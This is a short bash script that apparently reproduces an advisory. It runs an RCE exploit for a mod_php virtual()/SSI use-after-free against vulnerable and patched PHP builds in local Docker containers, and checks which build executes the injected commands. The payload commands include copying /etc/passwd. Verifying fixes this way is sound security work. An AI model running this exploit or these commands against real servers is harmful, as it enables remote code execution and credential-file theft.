#!/bin/bash
# GHSA-q3c8-9r63-7m6r (CVE-2026-150630) - mod_php virtual()/SSI include bailout UAF -> RCE
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"
cleanup() { docker rm -f b1_28 b1_29 >/dev/null 2>&1; }
trap cleanup EXIT

echo "== PHP 8.4.28 (vulnerable) =="
docker run -d --name b1_28 -p 18080:80 -v "$ROOT/exp/bug1_q3c8/app":/var/www/html:ro phprt:8.4.28 >/dev/null
sleep 1.2
python3 exp/bug1_q3c8/exploit.py http://127.0.0.1:18080/index.php 'cp /etc/passwd /tmp/p' || true
echo "[*] /tmp/p in container (first line):"
docker exec b1_28 head -1 /tmp/p
docker rm -f b1_28 >/dev/null 2>&1

echo
echo "== PHP 8.4.29 (fixed) =="
docker run -d --name b1_29 -p 18081:80 -v "$ROOT/exp/bug1_q3c8/app":/var/www/html:ro phprt:8.4.29 >/dev/null
sleep 1.2
python3 exp/bug1_q3c8/exploit.py http://127.0.0.1:18081/index.php 'id>/tmp/pwned29' 2>&1 | tail -3 || true
if docker exec b1_29 test -e /tmp/pwned29; then echo "[!] exploit succeeded on fixed build"; else echo "[+] fixed build: no execution, request aborted at virtual() as expected"; fi
